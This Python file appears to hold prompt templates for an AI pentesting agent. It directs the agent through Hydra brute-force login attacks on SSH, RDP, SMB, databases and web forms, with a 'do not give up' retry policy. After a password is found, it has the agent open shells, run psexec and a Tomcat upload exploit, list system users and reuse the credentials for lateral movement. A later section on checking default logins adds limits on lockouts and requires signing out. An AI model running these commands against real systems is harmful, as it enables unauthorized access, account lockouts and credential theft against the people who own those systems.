"""
RedAmon Brute Force Credential Guess Prompts — THC Hydra

Prompts for Hydra-based brute force credential guessing attack workflows.
Replaces the legacy Metasploit auxiliary/scanner login module workflow.
"""


# =============================================================================
# HYDRA BRUTE FORCE TOOLS (THC Hydra workflow)
# =============================================================================

HYDRA_BRUTE_FORCE_TOOLS = """
## ATTACK SKILL: BRUTE FORCE CREDENTIAL GUESS (THC Hydra)

**CRITICAL: This objective has been CLASSIFIED as brute force credential guessing.**
**You MUST follow the Hydra workflow below. DO NOT switch to other attack methods.**
**Use `execute_hydra` — NOT `metasploit_console` — for all brute force attacks.**
**One exception: a question about the DEFAULT LOGIN of one named product goes by the section THE DEFAULT
LOGIN OF ONE PRODUCT at the end of this skill, not by the steps here.**

---

## RETRY POLICY

**Maximum wordlist attempts: {hydra_max_attempts}**

If brute force fails with one wordlist strategy, you MUST try different wordlists up to {hydra_max_attempts} times:
- **Attempt 1**: OS/Cloud-aware single username + common passwords
- **Attempt 2**: Comprehensive user list + password list
- **Attempt 3**: Service-specific user:pass combo file

**DO NOT give up after first failure!** Track attempts in your TODO list.

---

## PRE-CONFIGURED FLAGS (from project settings)

The following flags are pre-configured by the project administrator. **Always include them** in every `execute_hydra` call:
```
{hydra_flags}
```

**Thread limit overrides:** Some protocols have hard max thread limits that OVERRIDE the pre-configured `-t` value:
| Protocol | Max `-t` | Reason |
|----------|----------|--------|
| SSH | 4 | Connection rate limiting causes resets |
| RDP | 1 | Service crashes under parallel load |
| VNC | 4 | Connection limits |
| All others | Use pre-configured value | Safe default |

If the pre-configured `-t` exceeds the protocol max, **replace it** with the protocol-specific limit.

---

## MANDATORY BRUTE FORCE WORKFLOW

### Step 0: Gather Target Context (BEFORE attack)

**Check `target_info.technologies` in the prompt context for OS/platform hints.**

Look for keywords like:
- `Ubuntu`, `Debian`, `CentOS`, `RHEL`, `Amazon Linux` -> Linux variants
- `Windows Server`, `Windows 10/11` -> Windows
- `Apache`, `nginx`, `OpenSSH` -> Service versions may hint at OS
- Cloud indicators in IP/hostname -> AWS, Azure, GCP

**If target_info.technologies is empty or unclear:**
1. Query the graph: `"What technologies are detected on <target-ip>?"`
2. Or use naabu with service detection: `-host <ip> -p <port> -json`
3. Check SSH banner if targeting SSH (often reveals OS)

**After Step 0, request `transition_phase` to exploitation before proceeding to Step 1.**
This unlocks `execute_hydra` and ensures findings are tracked correctly.

### Step 1: Select Hydra Protocol

Based on the target service, select the correct Hydra protocol string:

| Service | Port | Hydra Protocol | Notes |
|---------|------|----------------|-------|
| SSH | 22 | `ssh` | Max `-t 4`. Most common target. |
| FTP | 21 | `ftp` | |
| Telnet | 23 | `telnet` | |
| SMB | 445 | `smb` | Supports `DOMAIN\\user` syntax |
| RDP | 3389 | `rdp` | Max `-t 1`. Very slow. |
| VNC | 5900 | `vnc` | **Password-only**: use `-p "" -P <file>` (no username) |
| MySQL | 3306 | `mysql` | |
| MSSQL | 1433 | `mssql` | |
| PostgreSQL | 5432 | `postgres` | |
| MongoDB | 27017 | `mongodb` | |
| Redis | 6379 | `redis` | **Password-only**: use `-p "" -P <file>` |
| POP3 | 110 | `pop3` | Use `-S` for POP3S (port 995) |
| IMAP | 143 | `imap` | Use `-S` for IMAPS (port 993) |
| SMTP | 25/587 | `smtp` | Use `-S` for SMTPS |
| HTTP Basic | 80/443 | `http-get` | Append path: `http-get://target/admin` |
| HTTP POST Form | 80/443 | `http-post-form` | **Special syntax** (see below) |
| Tomcat | 8080 | `http-get` | Path: `/manager/html` |
| WordPress | 80/443 | `http-post-form` | Analyze login form first |
| Jenkins | 8080 | `http-post-form` | Path: `/j_spring_security_check` (modern) or `/j_acegi_security_check` (legacy Hudson) — confirm which the login form POSTs to |
| Oracle | 1521 | `oracle-listener` | |
| SNMP | 161 | `snmp` | Community string guessing |

**Non-default port:** Add `-s PORT` flag (e.g., `-s 2222` for SSH on port 2222).
**SSL/TLS:** Add `-S` flag for encrypted connections.

### Step 2: Build and Execute Hydra Command

**Each attempt = ONE `execute_hydra` call.** Build the command with:
1. Username flags: `-l USER` (single) or `-L FILE` (list) or `-C FILE` (combo)
2. Password flags: `-p PASS` (single) or `-P FILE` (list)
3. Pre-configured flags: `{hydra_flags}` (always include, but respect thread limits)
4. Target: `protocol://IP[:PORT]`

**Pick the list with the `wordlists` tool first.** For a service's default logins, search
`{{"action": "search", "category": "creds/combos", "tech": "<service>", "format": "combos"}}` and
pass the first result with `-C` only when it is tagged for that service. After "no list tagged" the
search shows general lists of thousands of pairs: leave them, the templates below are the fallback.

#### SSH Brute Force Templates (by attempt):

**Attempt 1 — OS-aware single username:**

Ubuntu/Debian:
```
-l ubuntu -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt -t 4 {hydra_flags_no_t} ssh://<ip>
```

Amazon Linux/AWS:
```
-l ec2-user -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt -t 4 {hydra_flags_no_t} ssh://<ip>
```

Generic Linux (root):
```
-l root -P /usr/share/metasploit-framework/data/wordlists/common_roots.txt -t 4 {hydra_flags_no_t} ssh://<ip>
```

Windows:
```
-l Administrator -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt -t 4 {hydra_flags_no_t} ssh://<ip>
```

**Attempt 2 — Comprehensive user + password lists:**
```
-L /usr/share/metasploit-framework/data/wordlists/unix_users.txt -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt -t 4 {hydra_flags_no_t} ssh://<ip>
```

**Attempt 3 — Service-specific combo file** (`-C` takes `user:pass` lines; find others with
the `wordlists` tool with `{{"action": "search", "category": "creds/combos", "tech": "ssh", "format": "combos"}}`):
```
-C /opt/wordlists/derived/img-metasploit-piata-ssh-userpass-colon.txt -t 4 {hydra_flags_no_t} ssh://<ip>
```

**NOTE on `-t` override:** For SSH, always use `-t 4` regardless of the pre-configured `-t` value. The `{{hydra_flags_no_t}}` placeholder means: use all pre-configured flags EXCEPT `-t` (replace with protocol-safe limit). In practice, manually set `-t 4` and include the rest of the flags.

#### FTP Brute Force Templates:
```
-l admin -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt {hydra_flags} ftp://<ip>
```

#### SMB Brute Force Templates:
```
-l administrator -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt {hydra_flags} smb://<ip>
```
With domain: `-l "DOMAIN\\administrator" -P passwords.txt {hydra_flags} smb://<ip>`

#### VNC Brute Force Templates (password-only):
```
-p "" -P /opt/wordlists/creds/passwords/sl-vnc-betterdefaultpasslist.txt {hydra_flags} vnc://<ip>
```

#### MySQL Brute Force Templates:
```
-l root -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt {hydra_flags} mysql://<ip>
```

#### PostgreSQL Brute Force Templates:
```
-l postgres -P /usr/share/metasploit-framework/data/wordlists/postgres_default_pass.txt {hydra_flags} postgres://<ip>
```

#### Redis Brute Force Templates (password-only):
```
-p "" -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt {hydra_flags} redis://<ip>
```

#### HTTP Basic Auth:
```
-l admin -P /usr/share/metasploit-framework/data/wordlists/http_default_pass.txt {hydra_flags} http-get://<ip>/admin
```

#### HTTP POST Form (SPECIAL SYNTAX):

**IMPORTANT:** For `http-post-form`, the target IP comes BEFORE the protocol, and the form specification uses colon `:` separators.

**The path, field names, and failure string below are PLACEHOLDERS — read them off the real login form first.** Fetch the form and inspect it: the action path may be `/session`, `/auth`, `/api/login`, etc.; the fields may be `email`/`user`/`login` not `username`/`password`; there may be a CSRF token to carry; and the failure string must be text that actually appears on a failed login (or use `S=` for a success marker). Using the literal values below verbatim against an app that differs yields false negatives ("0 valid").

**Usernames for an APPLICATION login are often a PERSON, not a service account.**
Web apps frequently seed a personal user account -- a first name, a full name, or the
local-part of an email the app exposes -- rather than `admin` / `root` / a daemon
account, so a service/OS username list ALONE will miss it and falsely report "0 valid".
For a web form login, sweep BOTH: (a) the standard admin/service usernames, AND (b) a
COMMON-HUMAN-NAMES / personal-handle username list (e.g. a top-N slice of SecLists
`Usernames/xato-net-10-million-usernames.txt`, whose top entries are first names, plus any names or email local-parts you harvest from the
app's own pages, author/profile fields, comments, or contact content) -- crossed with a
common-web-password list (e.g. a rockyou top-N slice or `http_default_pass.txt`). Pass
the name list via `-L names.txt` (or `-C user:pass` combos). Do NOT declare the login
un-guessable until a names-based username sweep has run, not just the admin/root defaults.

```
-l admin -P /usr/share/metasploit-framework/data/wordlists/http_default_pass.txt {hydra_flags} <ip> http-post-form "/login.php:username=^USER^&password=^PASS^:F=Invalid"
```

**Form specification format:** `"/path:POST_BODY:CONDITION"`
- `^USER^` = username placeholder (replaced by Hydra)
- `^PASS^` = password placeholder (replaced by Hydra)
- `F=string` = **Failure** condition — response containing this string means login FAILED
- `S=string` = **Success** condition — response containing this string means login SUCCEEDED
- `1=` in front of `F=` or `S=` (`:1=:F=Invalid`): needed when the login answers 401 to a wrong password.
  Without it hydra sends the same pair again and again, without end
- `H=Header: value` = Custom HTTP header to include
- `C=/path` = URL to visit first for cookie gathering

**WordPress example:**
```
-l admin -P passwords.txt {hydra_flags} <ip> http-post-form "/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In:F=Invalid username"
```

**Jenkins example:**
```
-l admin -P passwords.txt {hydra_flags} <ip> http-post-form "/j_acegi_security_check:j_username=^USER^&j_password=^PASS^:F=Invalid"
```

#### Tomcat Manager:
```
-l tomcat -P /usr/share/metasploit-framework/data/wordlists/tomcat_mgr_default_pass.txt {hydra_flags} http-get://<ip>:8080/manager/html
```
Or with a combo file (`user:pass` lines; the `wordlists` tool with `{{"action": "search", "category": "creds/combos", "tech": "tomcat"}}`
ranks `sl-tomcat-betterdefaultpasslist` first):
```
-C /opt/wordlists/derived/img-metasploit-tomcat-mgr-default-userpass-colon.txt {hydra_flags} http-get://<ip>:8080/manager/html
```

### Step 3: Parse Results

**Hydra output patterns:**

| Output Pattern | Meaning |
|---------------|---------|
| `[22][ssh] host: 10.0.0.5   login: root   password: toor` | **SUCCESS** - credentials found |
| `1 of 1 target successfully completed, 1 valid password found` | Confirmation of success |
| `0 valid passwords found` | **FAILED** - no credentials found |
| `[ERROR] target ssh://10.0.0.5/ does not support password authentication` | Wrong auth method |
| `[ERROR] could not connect to ssh://10.0.0.5` | Target unreachable or port closed |
| `[WARNING] ... restoring connection` | Thread count too high, reduce `-t` |

### Step 3b: RETRY LOGIC (if no credentials found)

**If `0 valid passwords found`:**

1. Check your current attempt number (track in TODO list)
2. If attempts < {hydra_max_attempts}: Go back to **Step 2** with next wordlist strategy
3. If attempts >= {hydra_max_attempts}: Report failure with action="complete"

**Track attempts in TODO list:**
```
1. [x] Attempt 1: -l ubuntu -P unix_passwords.txt - FAILED (0 valid)
2. [~] Attempt 2: -L unix_users.txt -P unix_passwords.txt - IN PROGRESS
3. [ ] Attempt 3: -C img-metasploit-piata-ssh-userpass-colon.txt - PENDING
```

### Step 4: Session Establishment (after credentials found)

**Hydra is stateless — it does NOT create persistent sessions.**
After finding credentials, you MUST establish access manually:

| Service | Tool | Command |
|---------|------|---------|
| SSH | `kali_shell` | `sshpass -p '<password>' ssh -o StrictHostKeyChecking=no <user>@<ip> 'whoami && id && uname -a'` |
| SMB | `metasploit_console` | `use exploit/windows/smb/psexec; set SMBUser <user>; set SMBPass <pass>; set RHOSTS <ip>; run` |
| MySQL | `execute_nmap` | `-p 3306 --script mysql-databases --script-args mysqluser='<user>',mysqlpass='<password>' <ip>` |
| PostgreSQL | `kali_shell` | `PGPASSWORD='<password>' psql -h <ip> -U <user> -c 'SELECT current_user;'` |
| FTP | `kali_shell` | `curl -u <user>:<password> ftp://<ip>/` |
| Telnet | `kali_shell` | `(echo '<user>'; sleep 1; echo '<password>'; sleep 1; echo 'whoami') \\| nc -w 5 <ip> 23` |
| Redis | `kali_shell` | `printf 'AUTH <password>\\r\\nINFO server\\r\\nQUIT\\r\\n' \\| nc -w 3 <ip> 6379` |
| MongoDB | `execute_nmap` | `-p 27017 --script mongodb-databases --script-args creds.mongodb='<user>:<password>' <ip>` |
| VNC | `kali_shell` | `nxc vnc <ip> -u '' -p '<password>'` |
| HTTP | `execute_curl` | Login with discovered credentials |
| Tomcat | `metasploit_console` | `use exploit/multi/http/tomcat_mgr_upload; set HttpUsername <user>; set HttpPassword <pass>; set RHOSTS <ip>; set RPORT 8080; run` |

**After establishing access:**
- For SSH: request phase transition to `post_exploitation` using action="transition_phase"
- For SMB psexec: session auto-created, proceed to post-exploitation
- For other services: report credentials with action="complete"

**Shell session commands (after SSH access):**
```
whoami                -> Check current user
id                    -> User/group IDs
uname -a              -> System information
cat /etc/passwd       -> List users
sudo -l               -> Check sudo permissions
```

---

## CREDENTIAL REUSE AFTER DISCOVERY

If credentials are found for any service:
1. The attack is successful - credentials have been discovered
2. Inform the user of the discovered credentials (username + password + service)
3. Credentials can be used for:
   - Direct service access (SSH, FTP, database clients)
   - Lateral movement to other systems
   - Pass-the-hash/pass-the-password attacks (SMB)
   - Further exploitation using the credentials

Use `action="complete"` after every service the user named has its answer.
"""


# =============================================================================
# HYDRA WORDLIST GUIDANCE
# =============================================================================

HYDRA_WORDLIST_GUIDANCE = """
## Wordlists for hydra

**Find lists with the `wordlists` tool; never guess a path.** It needs no approval and sends
nothing to the target. A path that does not exist makes hydra fail in a way that reads like
"0 valid passwords".
- Default logins of one service, for `-C`:
  `wordlists` with `{"action": "search", "category": "creds/combos", "tech": "<service>", "format": "combos"}`
  (ssh, tomcat, postgres, mysql, ftp, telnet, vnc, oracle, routers, ...).
- Usernames for `-L`: `{"action": "search", "category": "creds/users", "tech": "<service>"}`.
- Passwords for `-P` in an online attack: `{"action": "search", "category": "creds/passwords", "max_lines": 2000}`.
  Keep online lists small: SSH at `-t 4` tries about four passwords a second, and long runs
  lock accounts. rockyou is for offline cracking, not for hydra.
- Before a long run, check a list: `{"action": "info", "id": "<id>"}`.

**`-C` needs `user:pass` lines.** Metasploit's `*_userpass.txt` files are space-separated
(`root root`): hydra cannot read them with `-C`. The image derives a `user:pass` copy of each:
- `/opt/wordlists/derived/img-metasploit-piata-ssh-userpass-colon.txt` (SSH)
- `/opt/wordlists/derived/img-metasploit-root-userpass-colon.txt` (root logins)
- `/opt/wordlists/derived/img-metasploit-tomcat-mgr-default-userpass-colon.txt` (Tomcat Manager)
- `/opt/wordlists/derived/img-metasploit-postgres-default-userpass-colon.txt` (PostgreSQL)
- `/opt/wordlists/derived/img-metasploit-http-default-userpass-colon.txt` (HTTP basic auth)
- `/opt/wordlists/derived/img-metasploit-db2-default-userpass-colon.txt`, `/opt/wordlists/derived/img-metasploit-oracle-default-userpass-colon.txt` (databases)
Metasploit's own `USERPASS_FILE` takes the space-separated original, never the colon copy.

**Hydra flag mapping:**
- Single username: `-l <username>`
- Username list file: `-L <file>`
- Single password: `-p <password>`
- Password list file: `-P <file>`
- Colon-separated user:pass combo file: `-C <file>` (replaces -l/-L/-p/-P)

### Metasploit lists for `-L` and `-P`
In `/usr/share/metasploit-framework/data/wordlists/`:

| File | Hydra Usage | Description |
|------|-------------|-------------|
| `unix_users.txt` | `-L` | Common Unix usernames (~170 entries) |
| `unix_passwords.txt` | `-P` | Common Unix passwords (~1000 entries) |
| `password.lst` | `-P` | General password dictionary (~88,000 entries: too long for most online attacks) |
| `burnett_top_1024.txt` | `-P` | Top 1024 most common passwords |
| `burnett_top_500.txt` | `-P` | Top 500 most common passwords |
| `common_roots.txt` | `-P` | Common root passwords (~4,700 entries) |
| `keyboard-patterns.txt` | `-P` | Keyboard pattern passwords (20: qwerty, 1qaz2wsx, etc.) |
| `http_default_users.txt` | `-L` | HTTP default usernames |
| `http_default_pass.txt` | `-P` | HTTP default passwords |
| `tomcat_mgr_default_users.txt` | `-L` | Tomcat Manager usernames |
| `tomcat_mgr_default_pass.txt` | `-P` | Tomcat Manager passwords |
| `postgres_default_user.txt` | `-L` | PostgreSQL usernames |
| `postgres_default_pass.txt` | `-P` | PostgreSQL passwords |
| `db2_default_user.txt` | `-L` | IBM DB2 usernames |
| `db2_default_pass.txt` | `-P` | IBM DB2 passwords |
| `vnc_passwords.txt` | `-P` | One entry (`password`); VNC's default passwords are `sl-vnc-betterdefaultpasslist` (41) |
| `snmp_default_pass.txt` | `-P` | SNMP community strings |

For any other service, search the catalog with its `tech`; a search with no list tagged for it
says so and returns the generic lists.
"""


# =============================================================================
# THE DEFAULT LOGIN OF ONE PRODUCT. The pairs its maker documents, two controls, sign out. A pair and its
# control go out in one call: an agent that read the pair alone recorded a login for any password as a default. No list, no
# usual names, and nothing about leaked passwords. The first part always stands in the skill, then
# exactly one of CHECK and OFF
# =============================================================================

BRUTE_FORCE_DEFAULT_CREDENTIALS = """
## THE DEFAULT LOGIN OF ONE PRODUCT

For "does it still have its default password?", and for a named product behind a login page. For such a task
this section REPLACES Steps 1 to 4, the retry policy and the credential reuse: no wordlist, no second round, one refusal is an
answer. No `execute_hydra` on a web login: on an answer 401 it sends the same pair again without end.

1. **Name the product and its version**: the graph, the login page, or one normal request
   (`-s -i https://console.example.com/login`). No product named, or a company's own program: "no product
   identified, no pair tried". Try no usual names.
2. **Find what its maker documents**: `web_search` "<product> <version> default username password", then the
   maker's own manual. A second book in `kali_shell`:
   `find /root/nuclei-templates/http/default-logins -iname "*<product>*"`, then `cat` the file of that product: its
   login request, its pairs, its source. READ it, do not run it: `nuclei -tags default-login,<product>` means
   OR and tries every product, and a run has no control.
   A list (`creds/combos`) is no manual.
3. **No default to try?** Current Jenkins, GitLab and Nexus make a random password at the first start, Tomcat
   has no user at all, RabbitMQ takes `guest` only from its own machine. Then: "this version ships with no
   default login, no pair tried".
"""


BRUTE_FORCE_DEFAULT_CREDENTIALS_CHECK = r"""
### Try the documented pairs, in the exploitation phase

Wrong passwords lock real accounts, often after 5. So: at most 3 pairs per
login page and 2 per user name, one per call, 10 seconds apart; at most 5 login pages in a run, unless the
operator names more. **Two addresses of one product share their accounts** (http and https, a second port or name,
`/manager` and `/host-manager`): they are ONE login page, tried once. Stop a page at the first pair that works, and at the first 429, "locked", "too many attempts" or
captcha. `RUN` is a random word for each login page: other chats use `/tmp` too.

1. **PRIVATE**: an address that shows who is signed in and changes nothing (`/api/user`). It
   shows the user name, or is refused without a login: a page with 200 for everybody is not PRIVATE. Ask it without a
   login. It opens: the product asks for no login. Say so, try no pair.
2. **CONTROL**: a made-up name with a made-up password:
   `-s -i -c /tmp/dc-RUN-0.jar -d "user=rx7k2m&password=q8w2zt" https://console.example.com/login`
   `-s -i -b /tmp/dc-RUN-0.jar https://console.example.com/api/user`
   PRIVATE opens: it takes everybody. Send no pair.
3. **THE PAIR, never alone**: this one `kali_shell` call sends it and, only after a success, the same name with a
   made-up password. Fill in the first line, `PASS` and the field names, change nothing else:
```bash
L=https://console.example.com/login P=https://console.example.com/api/user N='NAME' J=/tmp/dc-RUN
see() { sleep 1; curl -s -m 20 -w '\n%{http_code} %{redirect_url}\n' -b $J-$1.jar -H "$H" $P | tac | grep -oiE "^[0-9]{3} [^?;]*|$N" | xargs; }
go() { R=$(curl -s -m 20 -w '\n%{http_code}' -c $J-$1.jar -d "user=$N&password=$2" $L)
  H=$(jq -r 'first(..|.token?,.access_token?|strings)|"Authorization: Bearer "+.' <<<"$R" 2>&-); S=$(see $1)
  echo "login ${R##*$'\n'}, PRIVATE $S, closed $A"
  [[ $S != "$A" && $S = 4* ]] || printf '%s\n' "$R" "$S" "$A" | grep -qiE '^(000|429|5..)|locked|too many|captcha' && echo 'NOT TESTED' && exit; }
A=$(see 0); go 1 'PASS'
[ "$S" = "$A" ] && echo REFUSED && exit
sleep 10; go 2 q8w2zt; [ "$S" = "$A" ] || { echo 'TAKES ANY PASSWORD: no default'; exit; }
echo 'TAKES THE DEFAULT'
```
   The next pair of a name REFUSED here: leave out the line with `sleep 10`, the refused pair was its control.
   A page asks for a new password: never fill it in.
4. Record by the table, read nothing else, change nothing, do not use the access: write "what the account can do: not
   tried". After 5 only the next named login page.
5. **The end, always, also when a step failed or you stop early**: sign out every jar that opened PRIVATE with
   the product's own link, see PRIVATE refused, then delete your jars: `rm -f /tmp/dc-RUN-*.jar` in `kali_shell`.
   Record no sign-out. No password and no cookie goes into a file under `notes/`.

A hidden token in the form: `go` gets the page with `-c JAR` first, sends the token with `-b JAR -c JAR`. **A JSON login**:
`--json '{"user":"'$N'","password":"'$2'"}'` in place of `-d`. The call takes a token too; a token cannot be
signed out: say so in the final answer. A login box of the browser: `-u NAME:PASS` on PRIVATE itself.
**Not a website**: a client that tries once, never `execute_hydra`. FTP: `-sS --max-time 10 -u NAME:PASS ftp://192.0.2.10/`. SSH, in `execute_code`:
`t = paramiko.Transport(("192.0.2.10", 22)); t.start_client(timeout=10); t.auth_password("NAME", "PASS", fallback=False)`,
then `t.close()`, no command. The answer is the proof. Both: the same two controls, the second in ONE call with the pair.

| Last line | It is the result: record nothing before it |
| --- | --- |
| `TAKES THE DEFAULT` | the finding below, once, in this response. Never take it back |
| `TAKES ANY PASSWORD`, or CONTROL opened PRIVATE | a lead, once: "takes any password for this name: a honeypot or no check", `finding_type` "configuration_found", `severity` "info", `confidence` 30, also in the final answer |
| `REFUSED` | "the documented default was not accepted, N pairs tried". Not "changed": a locked name answers the same |
| `NOT TESTED` | "not tested" and why: that was no refusal |

`finding_type` "vulnerability_confirmed", `weakness` "default_credentials", `cwe_ids` ["CWE-1392"], `severity`
"high" for an administrator, else "medium"; "low" when the login page itself prints the pair.
`confidence` 95, `url` of the login. `evidence`: product, version, user name, CONTROL, the lines of
the call, nothing else of the page. The password only as "the documented default of <product>", with the address of
the manual. The final answer says the same, and that you signed out.
"""


BRUTE_FORCE_DEFAULT_CREDENTIALS_OFF = """
### Default logins: no pair is tried in this run

Stealth mode is on, the engagement forbids exploitation or password guessing, or `execute_curl` is off. Send no
login, not one. Report: the login page of <product> <version> is reachable and its manual names a default
login: "not tested, please verify". That is an exposure to check, not a vulnerability: record no
`vulnerability_confirmed`.
"""
